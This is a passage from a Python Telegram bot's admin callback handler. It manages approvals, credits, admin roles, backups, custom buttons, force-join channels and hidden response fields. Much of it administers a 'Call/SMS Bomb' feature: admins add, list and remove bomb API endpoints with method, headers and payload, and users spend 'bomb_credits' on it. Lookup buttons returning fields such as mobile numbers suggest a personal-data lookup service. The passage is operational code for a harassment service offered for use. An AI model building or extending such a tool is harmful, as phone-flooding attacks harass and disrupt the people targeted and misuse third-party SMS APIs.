        await q.edit_message_text(f"✅ **APPROVE ALL ON**\nApproved `{cnt}`.\n🌍 Global: 🟢 ON", parse_mode="Markdown", reply_markup=get_back_keyboard())
    elif data == "admin_unapprove_all":
        gm = load_global_mode(); gm["everyone_approved"] = False; save_global_mode(gm)
        save_approved(set()); save_pending(set())
        await q.edit_message_text("❌ **UNAPPROVE ALL ON**\n🌍 Global: ⚪ OFF", parse_mode="Markdown", reply_markup=get_back_keyboard())
    elif data == "admin_block":
        context.user_data["admin_action"] = "block_id"
        await q.edit_message_text("🚫 Send IDs:", reply_markup=get_back_keyboard())
    elif data == "admin_unblock":
        context.user_data["admin_action"] = "unblock"
        await q.edit_message_text("✅ Send IDs:", reply_markup=get_back_keyboard())
    elif data == "admin_user_notes":
        context.user_data["admin_action"] = "view_notes"
        await q.edit_message_text("📝 Send User ID:", reply_markup=get_back_keyboard())
    elif data == "admin_addcredits":
        context.user_data["admin_action"] = "addcredits"
        await q.edit_message_text("➕ **ADD CREDITS**\n━━━━━━━━━━━━━━━━━━━━━━\nSend `User_ID Amount` (e.g. `123456789 10`)\nOr send just User ID(s):", reply_markup=get_back_keyboard())
    elif data == "admin_removecredits":
        context.user_data["admin_action"] = "removecredits_id"
        await q.edit_message_text("🗑️ **REMOVE CREDITS**\n━━━━━━━━━━━━━━━━━━━━━━\nSend `User_ID Amount` (e.g. `123456789 5`)\nOr send `User_ID all` to remove all\nOr send just User ID(s):", reply_markup=get_back_keyboard())
    elif data == "admin_credits_list":
        all_data = load_data(); users = load_all_users()
        lines = ["💳 **CREDITS**\n"]; count = 0
        for us, ud in all_data.items():
            c = ud.get("bomb_credits", 0)
            if c > 0:
                count += 1; au = users.get(us, {})
                lines.append(f"{count}. `{us}` – {au.get('full_name') or ud.get('name','Unknown')} – 💳 `{c}`\n")
        txt = "\n".join(lines) if count > 0 else "📭 None."
        await q.edit_message_text(txt[:4000], parse_mode="Markdown", reply_markup=get_back_keyboard())
    elif data == "admin_user_details":
        context.user_data["admin_action"] = "user_details"
        await q.edit_message_text("👤 Send User ID:", reply_markup=get_back_keyboard())
    elif data == "admin_promote":
        kb = [[InlineKeyboardButton(pn, callback_data=f"promoteperm:{pk}")] for pk, pn in PERMISSION_LEVELS.items()]
        kb.append([InlineKeyboardButton("👑 Promote ALL as Full", callback_data="promoteperm:all_full")])
        kb.append([InlineKeyboardButton("🔙 Return", callback_data="admin_back")])
        await q.edit_message_text("👑 **PROMOTE**", reply_markup=InlineKeyboardMarkup(kb))
    elif data == "admin_demote":
        context.user_data["admin_action"] = "demote_admin"
        await q.edit_message_text("🚫 Send User ID:", reply_markup=get_back_keyboard())
    elif data == "admin_list_admins":
        extra = list(load_extra_admins()); users = load_all_users(); perms = load_admin_perms()
        txt = "👑 **SUPER ADMINS**\n" + "\n".join([f"• `{a}`" for a in ADMIN_IDS])
        txt += f"\n\n👑 **EXTRA ADMINS** ({len(extra)})\n"
        if not extra: txt += "None"
        else:
            for i, a in enumerate(extra, 1):
                au = users.get(str(a), {}); perm = perms.get(str(a), "full")
                txt += f"{i}. `{a}` – {au.get('full_name','?')}\n   🔐 {PERMISSION_LEVELS.get(perm,perm)}\n\n"
        await q.edit_message_text(txt, parse_mode="Markdown", reply_markup=get_back_keyboard())
    elif data.startswith("promoteperm:"):
        perm = data.split(":",1)[1]
        if perm == "all_full":
            apr = load_approved(); ea = load_extra_admins(); perms = load_admin_perms(); cnt = 0
            for u in apr:
                if u not in ADMIN_IDS: ea.add(u); perms[str(u)] = "full"; cnt += 1
            save_extra_admins(ea); save_admin_perms(perms)
            await q.edit_message_text(f"👑 `{cnt}` users promoted!", reply_markup=get_back_keyboard())
        else:
            context.user_data["promote_perm"] = perm; context.user_data["admin_action"] = "promote_with_perm"
            await q.edit_message_text(f"👑 {PERMISSION_LEVELS[perm]}\n\nSend User ID:", reply_markup=get_back_keyboard())
    elif data == "admin_list_approved":
        lst = list(load_approved())
        if not lst: await q.edit_message_text("📋 None.", reply_markup=get_back_keyboard()); return
        users = load_all_users(); approvals = load_approvals()
        txt = f"📋 **APPROVED** ({len(lst)})\n\n"
        for i, u in enumerate(lst, 1):
            au = users.get(str(u), {}); a_info = approvals.get(str(u), {})
            exp = a_info.get("expires"); expiry = "♾️" if a_info.get("duration_days", 0) == 0 and a_info.get("approved") else (to_ist_str(exp) if exp else "-")
            txt += f"{i}. `{u}` – {au.get('full_name','?')}\n   ⏰ {expiry}\n\n"
        await q.edit_message_text(txt[:4000], parse_mode="Markdown", reply_markup=get_back_keyboard())
    elif data == "admin_list_pending":
        lst = list(load_pending())
        if not lst: await q.edit_message_text("📋 None.", reply_markup=get_back_keyboard()); return
        users = load_all_users()
        txt = f"⏳ **PENDING** ({len(lst)})\n\n"
        for i, u in enumerate(lst, 1):
            au = users.get(str(u), {})
            txt += f"{i}. `{u}` – {au.get('full_name','?')} (@{au.get('username','N/A')})\n"
        await q.edit_message_text(txt[:4000], parse_mode="Markdown", reply_markup=get_back_keyboard())
    elif data == "admin_list_blocked":
        lst = list(load_blocked())
        if not lst: await q.edit_message_text("📋 None.", reply_markup=get_back_keyboard()); return
        users = load_all_users(); br = load_ban_reason()
        txt = f"🚫 **BLOCKED** ({len(lst)})\n\n"
        for i, u in enumerate(lst, 1):
            au = users.get(str(u), {}); reason = br.get(str(u), 'No reason')
            txt += f"{i}. `{u}` – {au.get('full_name','?')}\n   📌 _{reason}_\n\n"
        await q.edit_message_text(txt[:4000], parse_mode="Markdown", reply_markup=get_back_keyboard())
    elif data == "admin_clear_logs":
        save_query_log([]); await q.edit_message_text("🗑️ Cleared.", reply_markup=get_back_keyboard())
    elif data == "admin_toggle_maintenance":
        mt = load_maintenance(); mt["enabled"] = not mt.get("enabled", False); save_maintenance(mt); invalidate_menu_cache()
        await q.edit_message_text(f"🔧 Maintenance: **{'🛠️ ON' if mt['enabled'] else '✅ OFF'}**", parse_mode="Markdown", reply_markup=get_cached_menu())
    elif data == "admin_set_owner_username":
        cfg = load_config(); context.user_data["admin_action"] = "set_owner_username"
        await q.edit_message_text(f"👤 **SET OWNER USERNAME**\n\nCurrent: `@{cfg.get('owner_username','Skyler7565').lstrip('@')}`\n\nSend new username without @:", parse_mode="Markdown", reply_markup=get_back_keyboard())
    elif data == "admin_set_welcome":
        w = load_welcome(); context.user_data["admin_action"] = "set_welcome"
        await q.edit_message_text(f"👋 **Welcome**\n\nStatus: `{'✅ ON' if w.get('enabled') else '🚫 OFF'}`\nMsg: `{w.get('message','')[:100]}`\n\nSend new (or `off`):", parse_mode="Markdown", reply_markup=get_back_keyboard())
    elif data == "admin_backup":
        try:
            zip_buf = io.BytesIO()
            files = [DATA_FILE, BLOCK_FILE, PENDING_FILE, APPROVED_FILE, QUERY_LOG_FILE, CUSTOM_BUTTONS_FILE, FORCE_JOIN_FILE, DM_PERMISSION_FILE, DM_MODE_FILE, ALL_USERS_FILE, EXTRA_ADMIN_FILE, HIDDEN_FIELDS_FILE, PER_BUTTON_FILE, STATS_FILE, BAN_REASON_FILE, USER_NOTES_FILE, MAINTENANCE_FILE, WELCOME_FILE, API_OVERRIDES_FILE, API_BACKUP_FILE, ADMIN_PERMS_FILE, GROUP_TRACK_FILE, GLOBAL_MODE_FILE, BOMB_APIS_FILE, HIDDEN_BUTTONS_FILE, LINK_BUTTONS_FILE, PAYMENT_FILE, APPROVALS_FILE, PAYMENT_VERIFY_FILE, PREMIUM_PENDING_FILE, CONFIG_FILE, PREFIX_MODES_FILE, REFERRAL_FILE, REDEEM_FILE]
            with zipfile.ZipFile(zip_buf, "w", zipfile.ZIP_DEFLATED) as z:
                for f in files:
                    if os.path.exists(f): z.write(f)
            zip_buf.seek(0); zip_buf.name = f"backup_{now_ist().strftime('%Y%m%d_%H%M%S')}.zip"
            await q.message.reply_document(document=zip_buf, caption="💾 Backup")
        except Exception as e: await q.edit_message_text(f"❌ {e}")
    # LINK / BUTTONS / BOMB
    elif data == "admin_add_link":
        context.user_data["admin_action"] = "add_link_name"
        await q.edit_message_text("🔗 **ADD LINK** – 1/4\n\nSend **button name**:", reply_markup=get_back_keyboard())
    elif data == "admin_list_links":
        lb = load_link_buttons()
        if not lb: await q.edit_message_text("📭 None.", reply_markup=get_back_keyboard()); return
        txt = f"🔗 **LINKS** ({len(lb)})\n\n"
        for n, e in lb.items(): txt += f"📛 **{n}**\n   🔘 `{e.get('btn_text','Open')}`\n   🔗 `{e.get('url','')[:60]}`\n\n"
        await q.edit_message_text(txt[:4000], parse_mode="Markdown", reply_markup=get_back_keyboard())
    elif data == "admin_del_link":
        lb = load_link_buttons()
        if not lb: await q.edit_message_text("📭 None.", reply_markup=get_back_keyboard()); return
        kb = [[InlineKeyboardButton(f"🗑️ {n}", callback_data=f"dellink:{n}")] for n in lb.keys()]
        kb.append([InlineKeyboardButton("🔙 Return", callback_data="admin_back")])
        await q.edit_message_text("🗑️ Select:", reply_markup=InlineKeyboardMarkup(kb))
    elif data.startswith("dellink:"):
        n = data[8:]; lb = load_link_buttons(); lb.pop(n, None); save_link_buttons(lb); invalidate_menu_cache()
        await q.edit_message_text(f"🗑️ Removed `{n}`.", parse_mode="Markdown", reply_markup=get_back_keyboard())
    elif data == "admin_add_button":
        context.user_data["admin_action"] = "add_button_name"
        await q.edit_message_text("➕ **1/3** Send button name:", reply_markup=get_back_keyboard())
    elif data == "admin_remove_button":
        cb = load_custom_buttons()
        if not cb: await q.edit_message_text("📭 None.", reply_markup=get_back_keyboard()); return
        kb = [[InlineKeyboardButton(f"🗑️ {n}", callback_data=f"delbtn_{n}")] for n in cb.keys()]
        kb.append([InlineKeyboardButton("🔙 Return", callback_data="admin_back")])
        await q.edit_message_text("🗑️ Select:", reply_markup=InlineKeyboardMarkup(kb))
    elif data == "admin_delete_button":
        kb = [[InlineKeyboardButton("⚙️ Remove Custom", callback_data="admin_remove_button")],
              [InlineKeyboardButton("🎯 Hide Default", callback_data="admin_hide_default_btn")],
              [InlineKeyboardButton("👁️ Show Hidden", callback_data="admin_show_default_btn")],
              [InlineKeyboardButton("🔙 Return", callback_data="admin_back")]]
        await q.edit_message_text("🗑️ **Delete Menu**", reply_markup=InlineKeyboardMarkup(kb))
    elif data == "admin_hide_default_btn":
        kb = []; all_d = list(BUTTON_LOOKUP_MAP.keys()) + ["💣 Call/SMS Bomb", "🔗 Refer & Earn", "🎟️ Redeem Code", "👤 My Account", "ℹ️ Help & Guide", "👑 Contact Owner"]
        h = load_hidden_buttons()
        for d in all_d:
            if d not in h: kb.append([InlineKeyboardButton(f"🙈 {d}", callback_data=f"hidebtn:{d}")])
        for n in load_custom_buttons().keys():
            if n not in h: kb.append([InlineKeyboardButton(f"🙈 ⚙️ {n}", callback_data=f"hidebtn:{n}")])
        for n in load_link_buttons().keys():
            if n not in h: kb.append([InlineKeyboardButton(f"🙈 🔗 {n}", callback_data=f"hidebtn:{n}")])
        kb.append([InlineKeyboardButton("🔙 Return", callback_data="admin_back")])
        if len(kb) == 1: await q.edit_message_text("📭 All hidden.", reply_markup=get_back_keyboard()); return
        await q.edit_message_text("🎯 Select to hide:", reply_markup=InlineKeyboardMarkup(kb))
    elif data.startswith("hidebtn:"):
        n = data.split(":", 1)[1]; h = load_hidden_buttons(); h.add(n); save_hidden_buttons(h)
        await q.edit_message_text(f"🙈 `{n}` hidden.", parse_mode="Markdown", reply_markup=get_back_keyboard())
    elif data == "admin_show_default_btn":
        h = load_hidden_buttons()
        if not h: await q.edit_message_text("📭 None.", reply_markup=get_back_keyboard()); return
        kb = [[InlineKeyboardButton(f"👁️ {n}", callback_data=f"showbtn:{n}")] for n in h]
        kb.append([InlineKeyboardButton("🔙 Return", callback_data="admin_back")])
        await q.edit_message_text("👁️ Select:", reply_markup=InlineKeyboardMarkup(kb))
    elif data.startswith("showbtn:"):
        n = data.split(":", 1)[1]; h = load_hidden_buttons(); h.discard(n); save_hidden_buttons(h)
        await q.edit_message_text(f"👁️ `{n}` visible.", parse_mode="Markdown", reply_markup=get_back_keyboard())
    elif data == "admin_list_buttons":
        cb = load_custom_buttons()
        if not cb: await q.edit_message_text("📭 None.", reply_markup=get_back_keyboard()); return
        txt = "📋 **Custom Buttons:**\n\n"
        for n, i in cb.items(): txt += f"• **{n}**\n  API: `{(i.get('api') or 'No API')[:60]}`\n\n"
        await q.edit_message_text(txt[:4000], parse_mode="Markdown", reply_markup=get_back_keyboard())
    elif data == "admin_bomb_menu":
        custom = load_custom_bomb_apis()
        kb = [[InlineKeyboardButton(f"➕ Add Bomb APIs ({len(custom)})", callback_data="admin_add_bomb_api")],
              [InlineKeyboardButton("📋 List", callback_data="admin_list_bomb_api"), InlineKeyboardButton("🗑️ Remove", callback_data="admin_remove_bomb_api")],
              [InlineKeyboardButton("🧹 Clear ALL", callback_data="admin_clear_bomb_api")],
              [InlineKeyboardButton("🔙 Return", callback_data="admin_back")]]
        await q.edit_message_text(f"💣 **BOMB API**\n📦 Default: `{len(BOMB_APIS)}`\n⚙️ Custom: `{len(custom)}`\n📊 Total: `{len(BOMB_APIS) + len(custom)}`", parse_mode="Markdown", reply_markup=InlineKeyboardMarkup(kb))
    elif data == "admin_add_bomb_api":
        context.user_data["admin_action"] = "add_bomb_api_text"
        await q.edit_message_text("💣 **Add Bomb APIs**\n\n**Formats (auto-detect):**\n`Name | URL | METHOD | {headers} | {data}`\n`Name | URL`\n`https://api.com/send`\n\nSend now:", parse_mode="Markdown", reply_markup=get_back_keyboard())
    elif data == "admin_list_bomb_api":
        custom = load_custom_bomb_apis()
        if not custom: await q.edit_message_text("📭 None.", reply_markup=get_back_keyboard()); return
        txt = f"💣 **CUSTOM** ({len(custom)})\n\n"
        for i, c in enumerate(custom, 1): txt += f"**{i}. {c['name']}**\n🔗 `{c['url'][:70]}`\n📮 {c.get('method','POST')}\n\n"
        if len(txt) > 4000:
            fd = io.BytesIO(txt.encode()); fd.name = "bomb_apis.txt"
            await q.message.reply_document(document=fd, caption="💣")
            await q.edit_message_text(f"📋 `{len(custom)}` sent.", reply_markup=get_back_keyboard())
        else: await q.edit_message_text(txt, parse_mode="Markdown", reply_markup=get_back_keyboard())
    elif data == "admin_remove_bomb_api":
        custom = load_custom_bomb_apis()
        if not custom: await q.edit_message_text("📭 None.", reply_markup=get_back_keyboard()); return
        kb = [[InlineKeyboardButton(f"🗑️ {c['name']}", callback_data=f"delbomb:{i}")] for i, c in enumerate(custom)]
        kb.append([InlineKeyboardButton("🔙 Return", callback_data="admin_back")])
        await q.edit_message_text("🗑️ Select:", reply_markup=InlineKeyboardMarkup(kb))
    elif data == "admin_clear_bomb_api":
        save_custom_bomb_apis([]); await q.edit_message_text("🧹 Cleared.", reply_markup=get_back_keyboard())
    elif data.startswith("delbomb:"):
        i = int(data.split(":")[1]); custom = load_custom_bomb_apis()
        if 0 <= i < len(custom):
            name = custom.pop(i)["name"]; save_custom_bomb_apis(custom)
            await q.edit_message_text(f"🗑️ Removed `{name}`.", reply_markup=get_back_keyboard())
    elif data == "admin_replace_api":
        context.user_data["admin_action"] = "replace_api_select"
        await q.edit_message_text("🔄 Select button whose API you want to replace:", reply_markup=button_selector_keyboard("replapi", include_global=False))
    elif data == "admin_undo_api":
        ov = load_api_overrides()
        if not ov: await q.edit_message_text("📭 None.", reply_markup=get_back_keyboard()); return
        kb = [[InlineKeyboardButton(f"↩️ {LOOKUP_TO_DISPLAY.get(k,k)}", callback_data=f"undoapi:{k}")] for k in ov.keys()]
        kb.append([InlineKeyboardButton("🔙 Return", callback_data="admin_back")])
        await q.edit_message_text("↩️ Select:", reply_markup=InlineKeyboardMarkup(kb))
    elif data == "admin_list_api_overrides":
        ov = load_api_overrides()
        if not ov: await q.edit_message_text("📭 None.", reply_markup=get_back_keyboard()); return
        txt = "📋 **API Overrides:**\n\n"
        for k, v in ov.items(): txt += f"• **{LOOKUP_TO_DISPLAY.get(k,k)}**\n  `{v[:80]}`\n\n"
        await q.edit_message_text(txt[:4000], parse_mode="Markdown", reply_markup=get_back_keyboard())
    elif data == "admin_set_prompt":
        context.user_data["admin_action"] = "set_prompt_select"
        await q.edit_message_text("✏️ Select:", reply_markup=button_selector_keyboard("setprompt"))
    elif data == "admin_hide_field":
        context.user_data["admin_action"] = "hide_field_select"
        await q.edit_message_text(
            "🙈 **HIDE FIELD**\n━━━━━━━━━━━━━━━━━━━━━━\n\n"
            "Select which button's responses to hide fields for, or select **GLOBAL (all)** to hide across all buttons:",
            parse_mode="Markdown",
            reply_markup=button_selector_keyboard("hidefield")
        )
    elif data == "admin_unhide_field":
        h = load_hidden_fields(); pb = load_per_button()
        txt = "👁️ **UNHIDE FIELD MANAGER**\n━━━━━━━━━━━━━━━━━━━━━━\n\n"
        if h:
            sorted_h = sorted(list(h))
            txt += f"🙈 **Global Hidden ({len(sorted_h)}):**\n"
            txt += ", ".join(f"`{x}`" for x in sorted_h) + "\n\n"
        else:
            txt += "🙈 **Global Hidden:** None\n\n"

        btn_hidden = pb.get("hidden", {})
        has_pb = any(flds for flds in btn_hidden.values())
        if has_pb:
            txt += "📌 **Per-Button Hidden:**\n"
            for btn, flds in btn_hidden.items():
                if flds:
                    disp = LOOKUP_TO_DISPLAY.get(btn, btn)
                    txt += f"• **{disp}** (`{btn}`): {', '.join(f'`{f}`' for f in flds)}\n"
            txt += "\n"
        else:
            txt += "📌 **Per-Button Hidden:** None\n\n"

        txt += "━━━━━━━━━━━━━━━━━━━━━━\n"
        txt += "✏️ **Send field name to unhide**\n"
        txt += "💡 _Multiple fields: `fld1, fld2`_\n"
        txt += "💡 _Specific button: `button:field` (e.g. `phone:mobile`)_\n"
        txt += "💡 _Send `reset_default` to restore defaults._\n"
        txt += "💡 _Send `clear_all` to unhide everything._"

        context.user_data["admin_action"] = "unhide_field"
        try:
            await q.edit_message_text(txt[:4000], parse_mode="Markdown", reply_markup=get_back_keyboard())
        except Exception:
            await q.edit_message_text(txt[:4000], reply_markup=get_back_keyboard())
    elif data == "admin_list_hidden":
        h = load_hidden_fields(); pb = load_per_button()
        txt = "📋 **ALL HIDDEN FIELDS**\n━━━━━━━━━━━━━━━━━━━━━━\n\n"
        if h:
            sorted_h = sorted(list(h))
            txt += f"🙈 **Global Hidden ({len(sorted_h)}):**\n"
            txt += ", ".join(f"`{x}`" for x in sorted_h) + "\n\n"
        else:
            txt += "🙈 **Global Hidden:** None\n\n"

        btn_hidden = pb.get("hidden", {})
        has_pb = any(flds for flds in btn_hidden.values())
        if has_pb:
            txt += "📌 **Per-Button Hidden:**\n"
            for btn, flds in btn_hidden.items():
                if flds:
                    disp = LOOKUP_TO_DISPLAY.get(btn, btn)
                    txt += f"• **{disp}** (`{btn}`): {', '.join(f'`{f}`' for f in flds)}\n"
        else:
            txt += "📌 **Per-Button Hidden:** None\n"

        try:
            await q.edit_message_text(txt[:4000], parse_mode="Markdown", reply_markup=get_back_keyboard())
        except Exception:
            await q.edit_message_text(txt[:4000], reply_markup=get_back_keyboard())
    elif data == "admin_addword_global":
        context.user_data["admin_action"] = "set_global_addword"
        await q.edit_message_text("📝 Send text for ALL responses:", reply_markup=get_back_keyboard())
    elif data == "admin_addword_button":
        context.user_data["admin_action"] = "addword_button_select"
        await q.edit_message_text("📝 Select:", reply_markup=button_selector_keyboard("addwordbtn"))
    elif data == "admin_remove_addword":
        pb = load_per_button(); aw = pb.get("add_words", {})
        if not aw: await q.edit_message_text("📭 None.", reply_markup=get_back_keyboard()); return
        kb = [[InlineKeyboardButton(f"🗑️ {('🌍 GLOBAL' if k=='__global__' else k)}", callback_data=f"delaw:{k}")] for k in aw.keys()]
        kb.append([InlineKeyboardButton("🔙 Return", callback_data="admin_back")])
        await q.edit_message_text("🗑️ Select:", reply_markup=InlineKeyboardMarkup(kb))
    elif data == "admin_list_addwords":
        pb = load_per_button(); aw = pb.get("add_words", {})
        if not aw: await q.edit_message_text("📭 None.", reply_markup=get_back_keyboard()); return
        txt = "📋 **Add Words:**\n\n"
        for k, v in aw.items():
            label = "🌍 GLOBAL" if k == "__global__" else f"📌 {LOOKUP_TO_DISPLAY.get(k,k)}"
            txt += f"{label}:\n`{v}`\n\n"
        await q.edit_message_text(txt[:4000], parse_mode="Markdown", reply_markup=get_back_keyboard())
    elif data == "admin_setword":
        context.user_data["admin_action"] = "setword_select"
        await q.edit_message_text("🎯 Select:", reply_markup=button_selector_keyboard("setwordbtn"))
    elif data == "admin_setword_specific":
        context.user_data["admin_action"] = "setword_spec_select"
        await q.edit_message_text("🎯 Select:", reply_markup=button_selector_keyboard("setwordspecbtn"))
    elif data == "admin_remove_setword":
        kb = [[InlineKeyboardButton("🎯 Remove Specific", callback_data="remsw_spec")],
              [InlineKeyboardButton("📌 Remove Button", callback_data="remsw_button")],
              [InlineKeyboardButton("🗑️ Remove ALL", callback_data="remsw_all")],
              [InlineKeyboardButton("🔙 Return", callback_data="admin_back")]]
        await q.edit_message_text("🗑️ **Remove Set Word**", reply_markup=InlineKeyboardMarkup(kb))
    elif data == "remsw_spec":
        pb = load_per_button(); ssw = pb.get("specific_set_words", {})
        if not ssw: await q.edit_message_text("📭 None.", reply_markup=get_back_keyboard()); return
        kb = []
        for btn, vals in ssw.items():
            for v in vals.keys(): kb.append([InlineKeyboardButton(f"🗑️ {LOOKUP_TO_DISPLAY.get(btn,btn)} | {v}", callback_data=f"delssw:{btn}|{v}")])
        kb.append([InlineKeyboardButton("🔙 Return", callback_data="admin_back")])
        await q.edit_message_text("🗑️ Select:", reply_markup=InlineKeyboardMarkup(kb))
    elif data == "remsw_button":
        pb = load_per_button(); sw = pb.get("set_words", {})
        if not sw: await q.edit_message_text("📭 None.", reply_markup=get_back_keyboard()); return
        kb = [[InlineKeyboardButton(f"🗑️ {LOOKUP_TO_DISPLAY.get(k,k)}", callback_data=f"delsw:{k}")] for k in sw.keys()]
        kb.append([InlineKeyboardButton("🔙 Return", callback_data="admin_back")])
        await q.edit_message_text("🗑️ Select:", reply_markup=InlineKeyboardMarkup(kb))
    elif data == "remsw_all":
        remove_all_set_words(); remove_all_specific_set_words()
        await q.edit_message_text("🗑️ All removed.", reply_markup=get_back_keyboard())
    elif data == "admin_json_add":
        context.user_data["admin_action"] = "json_add_select"
        await q.edit_message_text("📝 Select:", reply_markup=button_selector_keyboard("jsonadd"))
    elif data == "admin_json_remove":
        pb = load_per_button(); ja = pb.get("json_add", {})
        if not ja: await q.edit_message_text("📭 None.", reply_markup=get_back_keyboard()); return
        kb = []
        for btn, kv in ja.items():
            for k in kv.keys():
                label = "🌍 GLOBAL" if btn == "__global__" else LOOKUP_TO_DISPLAY.get(btn, btn)
                kb.append([InlineKeyboardButton(f"🗑️ {label} | {k}", callback_data=f"deljson:{btn}|{k}")])
        kb.append([InlineKeyboardButton("🔙 Return", callback_data="admin_back")])
        await q.edit_message_text("🗑️ Select:", reply_markup=InlineKeyboardMarkup(kb))
    elif data == "admin_json_list":
        pb = load_per_button(); ja = pb.get("json_add", {})
        if not ja: await q.edit_message_text("📭 None.", reply_markup=get_back_keyboard()); return
        txt = "📋 **JSON Adds:**\n\n"
        for btn, kv in ja.items():
            label = "🌍 GLOBAL" if btn == "__global__" else LOOKUP_TO_DISPLAY.get(btn, btn)
            txt += f"**{label}:**\n"
            for k, v in kv.items(): txt += f"  • `{k}`: `{v}`\n"
            txt += "\n"
        await q.edit_message_text(txt[:4000], parse_mode="Markdown", reply_markup=get_back_keyboard())
    elif data == "admin_protect_value":
        context.user_data["admin_action"] = "protect_select"
        await q.edit_message_text("🛡️ Select:", reply_markup=button_selector_keyboard("protectbtn"))
    elif data == "admin_unprotect_value":
        pb = load_per_button(); prot = pb.get("protected", {})
        if not prot: await q.edit_message_text("📭 None.", reply_markup=get_back_keyboard()); return
        kb = []
        for btn, vals in prot.items():
            for v in vals: kb.append([InlineKeyboardButton(f"🔓 {LOOKUP_TO_DISPLAY.get(btn,btn)} | {v}", callback_data=f"delprot:{btn}|{v}")])
        kb.append([InlineKeyboardButton("🔙 Return", callback_data="admin_back")])
        await q.edit_message_text("🔓 Select:", reply_markup=InlineKeyboardMarkup(kb))
    elif data == "admin_list_protected":
        pb = load_per_button(); prot = pb.get("protected", {})
        if not prot: await q.edit_message_text("📭 None.", reply_markup=get_back_keyboard()); return
        txt = "🛡️ **Protected:**\n\n"
        for btn, vals in prot.items():
            txt += f"**{LOOKUP_TO_DISPLAY.get(btn,btn)}:**\n"
            for v in vals: txt += f"  • `{v}`\n"
            txt += "\n"
        await q.edit_message_text(txt[:4000], parse_mode="Markdown", reply_markup=get_back_keyboard())
    elif data == "admin_group_only":
        context.user_data["admin_action"] = "grouponly_select"
        await q.edit_message_text("👥 Toggle:", reply_markup=button_selector_keyboard("grouponlybtn"))
    elif data == "admin_list_grouponly":
        pb = load_per_button(); go = pb.get("group_only", {})
        active = [k for k, v in go.items() if v]
        if not active: await q.edit_message_text("📭 None.", reply_markup=get_back_keyboard()); return
        txt = "👥 **Group-Only:**\n\n"
        for k in active: txt += f"• {LOOKUP_TO_DISPLAY.get(k,k)}\n"
        await q.edit_message_text(txt, parse_mode="Markdown", reply_markup=get_back_keyboard())
    elif data == "admin_add_forcejoin":
        context.user_data["admin_action"] = "add_forcejoin"
        await q.edit_message_text(
            "📢 *ADD FORCE JOIN*\n"
            "━━━━━━━━━━━━━━━━━━━━\n\n"
            "*Simple Pattern (Public Channel):*\n"
            "`@skylerdarkhub`\n"
            "ya\n"
            "`@skylerdarkhub | https://t.me/skylerdarkhub | skylerdarkhub`\n\n"
            "*Private Channel Pattern:*\n"
            "`-1001234567890 | https://t.me/+InviteLink | Channel Name`\n\n"
            "⚠️ *Important:*\n"
            "• Pehle bot ko channel/group me **Admin** banayein.\n"
            "• Personal User ID (`1134471909`) mat dalein — public channel ke liye `@username` best hai!",
            parse_mode="Markdown", reply_markup=get_back_keyboard())
    elif data == "admin_remove_forcejoin":
        js = load_force_joins()
        if not js: await q.edit_message_text("📭 None.", reply_markup=get_back_keyboard()); return
        kb = [[InlineKeyboardButton(f"🗑️ {j['name']}", callback_data=f"delfj_{i}")] for i, j in enumerate(js)]
        kb.append([InlineKeyboardButton("🔙 Return", callback_data="admin_back")])
        await q.edit_message_text("🗑️ Select:", reply_markup=InlineKeyboardMarkup(kb))
    elif data == "admin_list_forcejoins":
        js = load_force_joins()
        if not js: await q.edit_message_text("📭 None.", reply_markup=get_back_keyboard()); return
        lines = ["📋 <b>FORCE JOIN CHANNELS</b>", "━━━━━━━━━━━━━━━━━━━━", ""]
        for i, j in enumerate(js, 1):
            lines.append(f"<b>#{i}</b>\n" + await _diagnose_fj_channel(context.bot, j))
            lines.append("")
        lines.append("💡 <i>Tip: Use <code>/fjdebug &lt;user_id&gt;</code> to check a specific user's live status.</i>")
        await safe_edit_html(q.message, "\n".join(lines)[:4000], reply_markup=get_back_keyboard())
    elif data == "admin_grant_dm":
        context.user_data["admin_action"] = "grant_dm"
        await q.edit_message_text("🔓 Send User ID:", reply_markup=get_back_keyboard())
    elif data == "admin_revoke_dm":
        context.user_data["admin_action"] = "revoke_dm"
        await q.edit_message_text("🔒 Send User ID:", reply_markup=get_back_keyboard())
    elif data == "admin_dm_list":
        dm_users = list(load_dm_perm())
        if not dm_users: await q.edit_message_text("📭 None.", reply_markup=get_back_keyboard()); return
        users = load_all_users()
        txt = f"📩 **DM GRANTED** ({len(dm_users)})\n\n"
        for i, u in enumerate(dm_users, 1):
            au = users.get(str(u), {}); txt += f"{i}. `{u}` – {au.get('full_name','?')}\n"
        await q.edit_message_text(txt[:4000], parse_mode="Markdown", reply_markup=get_back_keyboard())
    elif data == "admin_group_track":
        groups = load_group_track()
        if not groups: await q.edit_message_text("📭 None.", reply_markup=get_back_keyboard()); return
        txt = f"🏘️ **GROUPS** ({len(groups)})\n\n"
        for i, (cid, g) in enumerate(groups.items(), 1):
            icon = "📢" if g.get("type") == "channel" else "👥"
            txt += f"{i}. {icon} **{g.get('title','Unknown')}**\n   🆔 `{cid}`\n   📊 `{g.get('searches',0)}`\n\n"
        if len(txt) > 4000:
            fd = io.BytesIO(txt.encode()); fd.name = f"groups_{now_ist().strftime('%Y%m%d')}.txt"
            await q.message.reply_document(document=fd, caption=f"🏘️ {len(groups)}")
            await q.edit_message_text("✅ Sent.", reply_markup=get_back_keyboard())
        else: await q.edit_message_text(txt[:4000], parse_mode="Markdown", reply_markup=get_back_keyboard())
    elif data == "admin_toggle_dm":
        dm = load_dm_mode(); dm["enabled"] = not dm.get("enabled", True); save_dm_mode(dm); invalidate_menu_cache()
        await q.edit_message_text(f"📩 DM: **{'✅ ON' if dm['enabled'] else '🚫 OFF'}**", parse_mode="Markdown", reply_markup=get_cached_menu())
    elif data.startswith("hidefield:"):
        btn = data.split(":", 1)[1]
        context.user_data["hide_field_target"] = btn
        context.user_data["admin_action"] = "hide_field_value"
        target_name = "Global (All Buttons)" if btn == "__global__" else (LOOKUP_TO_DISPLAY.get(btn, btn) if "LOOKUP_TO_DISPLAY" in globals() else btn)
        await q.edit_message_text(
            f"🙈 **Hide Field for {target_name}** (`{btn}`)\n\n"
            f"Send the field name(s) to hide in response output.\n\n"
            f"💡 *You can send multiple fields separated by commas (e.g. `status, note, credit`)*:",
            parse_mode="Markdown",
            reply_markup=get_back_keyboard()
        )
    elif data.startswith("addwordbtn:"):
        btn = data.split(":",1)[1]; context.user_data["addword_target"] = btn; context.user_data["admin_action"] = "set_button_addword"
        await q.edit_message_text(f"📝 Text for `{btn}`:", reply_markup=get_back_keyboard())
    elif data.startswith("setwordbtn:"):
        btn = data.split(":",1)[1]; context.user_data["setword_target"] = btn; context.user_data["admin_action"] = "setword_value"
        await q.edit_message_text(f"🎯 Response for `{btn}`:", reply_markup=get_back_keyboard())
